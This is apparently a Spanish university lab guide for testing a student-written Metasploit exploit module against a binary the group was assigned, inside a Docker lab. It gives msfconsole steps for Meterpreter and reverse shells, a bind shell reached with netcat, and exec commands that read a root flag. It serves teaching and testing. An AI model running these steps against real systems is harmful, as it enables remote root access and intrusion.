# Parte 3 — Batería de pruebas de payloads del módulo Metasploit

> Verificación de compatibilidad de payloads del módulo de explotación (Parte 3 del Trabajo Final SSI).
> Entorno de **laboratorio controlado**: contenedor/binario propio del grupo, con autorización del profesorado.
> El enunciado exige que el módulo sea *"compatible con los payloads soportados... y permitir la ejecución de cualquiera de ellos"* y verificarlo *"al menos con Meterpreter"*. Estas pruebas cubren ese requisito y añaden comprobaciones extra.

---

## 0. Variables del entorno (ajústalas a lo tuyo)

Antes de empezar, define tus valores. Los del ejemplo vienen de un montaje con Docker:

| Variable | Ejemplo | Qué es |
|----------|---------|--------|
| Módulo | `exploit/remote/ssiXX` | Ruta de **tu** módulo en `~/.msf4/modules/exploits/...` |
| `RHOSTS` | `172.17.0.2` | IP del contenedor/servicio objetivo (o `10.6.31.40` en remoto) |
| `RPORT` | `42XX` | Puerto del binario (grupo `SSIXX` → `42XX`; ej. `4210`) |
| `LHOST` | `172.17.0.1` | Tu IP (gateway del bridge Docker, o tu IP en la red del lab) |
| Arch | `x86` | Arquitectura del binario (usa `x64` si procede) |

Levanta el objetivo en local (si usas `socat` en vez de Docker):

```bash
socat TCP-LISTEN:42XX,reuseaddr,fork EXEC:./binario
```

Carga el módulo en `msfconsole`:

```text
reload_all
use exploit/remote/ssiXX
show options
set RHOSTS 172.17.0.2
set RPORT 42XX
```

---

## Prueba 1 — Meterpreter reverse TCP (la obligatoria)

**Payload:** `linux/x86/meterpreter/reverse_tcp`
Es el payload **por defecto** del módulo: al hacer `use` ya queda puesto. Verifica la sesión Meterpreter completa.

```text
use exploit/remote/ssiXX
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set RHOSTS 172.17.0.2
set RPORT 42XX
set LHOST 172.17.0.1
set LPORT 4444
exploit
```

**Resultado esperado:**
- `Sending stage (… bytes)` → `Meterpreter session 1 opened`.
- Dentro de la sesión: `getuid` → `root`, `ls /`, y lectura de la flag.

```text
meterpreter > getuid
meterpreter > ls /
meterpreter > cat /flag/flag.txt
```

---

## Prueba 2 — Shell inversa (staged)

**Payload:** `linux/x86/shell/reverse_tcp`
Comprueba que el módulo también sirve una shell de comandos inversa estándar.

```text
set PAYLOAD linux/x86/shell/reverse_tcp
set LHOST 172.17.0.1
set LPORT 4445
exploit
```

**Resultado esperado:**
- `Command shell session opened`.
- Comprobar que responde: `id`, `hostname`.

> Nota: usa un `LPORT` distinto al de la prueba 1 (p. ej. `4445`) para no chocar con un handler aún abierto.

---

## Prueba 3 — Bind shell (dos variantes)

**Payload:** `linux/x86/shell_bind_tcp`
Aquí el objetivo **abre un puerto** y te conectas tú. Útil para demostrar que el payload es intercambiable y que el módulo no depende de un reverse.

### Variante (a) — con el handler de Metasploit

```text
set PAYLOAD linux/x86/shell_bind_tcp
set RHOST 172.17.0.2
set LPORT 5555
exploit
```

**Resultado esperado:**
- `Started bind TCP handler against 172.17.0.2:5555`.
- Sesión establecida (`172.17.0.1:xxxxx -> 172.17.0.2:5555`).

### Variante (b) — conexión manual con netcat

Desactivas el handler de Metasploit y te conectas tú al puerto que abre el payload:

```text
set DisablePayloadHandler true
exploit
```

En otra terminal:

```bash
nc 172.17.0.2 5555
# luego: id; hostname; cat /flag/flag.txt
```

**Resultado esperado:** shell manual por netcat funcionando. Demuestra que el bind se abre de forma independiente al framework.

---

## Prueba 4 — Ejecución de comando (sin sesión)

**Payload:** `linux/x86/exec`
No abre sesión: ejecuta un comando directamente en el objetivo. Se verifica el efecto **fuera** de Metasploit (con `docker exec`).

### 4.1 — Leer la flag directamente

```text
set PAYLOAD linux/x86/exec
set CMD "id; hostname; cat /flag/flag.txt"
exploit
```

### 4.2 — Dejar evidencia en el sistema de ficheros

```text
set CMD "touch /tmp/pwned_exec; id > /tmp/whoami.txt"
exploit
```

**Resultado esperado:** `Sin sesión` (es lo normal con `exec`). Se comprueba el efecto desde fuera:

```bash
docker exec <nombre_contenedor> cat /tmp/whoami.txt
# → uid=0(root) ...
docker exec <nombre_contenedor> ls -l /tmp/pwned_exec
```

---

## Tabla de resultados (rellénala con tu módulo)

| # | Payload | Config usada | Resultado |
|---|---------|--------------|-----------|
| 1 | `linux/x86/meterpreter/reverse_tcp` | por defecto, `LHOST` propio, `LPORT 4444` | |
| 2 | `linux/x86/shell/reverse_tcp` | `LPORT 4445` | |
| 3 | `linux/x86/shell_bind_tcp` | (a) handler MSF `LPORT 5555` / (b) `DisablePayloadHandler true` + `nc` | |
| 4 | `linux/x86/exec` | `CMD` id/flag y touch | |

---

## Limpieza tras las pruebas

Para dejar el entorno limpio entre pruebas y al terminar:

```text
sessions -K            # cerrar todas las sesiones
jobs -K                # matar todos los handlers/jobs abiertos
```

Y borrar la evidencia de la prueba 4 si la dejaste:

```bash
docker exec <nombre_contenedor> rm -f /tmp/pwned_exec /tmp/whoami.txt
```

---

## Consejos para que salgan bien

- **Un `LPORT` por prueba abierta a la vez.** Si una prueba deja un handler vivo, el siguiente `exploit` puede fallar por puerto ocupado → `jobs -K`.
- **Arquitectura coherente:** el payload (`x86`/`x64`) debe coincidir con el binario; si no, no habrá sesión aunque el overflow funcione.
- **`LHOST` correcto:** en Docker suele ser la IP del bridge (`172.17.0.1`); en el lab, tu IP en esa red. Un `LHOST` mal puesto = el reverse no vuelve.
- **Validación en entorno limpio:** repite al menos la Prueba 1 en una instalación estándar de Metasploit con solo tu `.rb` copiado, para cumplir el requisito del enunciado.
- Que el módulo funcione con los 4 payloads es la evidencia de que usa `payload.encoded` y declara bien `Space`/`BadChars`/`Arch` (compatibilidad con cualquier payload).

---

*Uso estrictamente académico, sobre el binario asignado al grupo y en el entorno de laboratorio autorizado.*
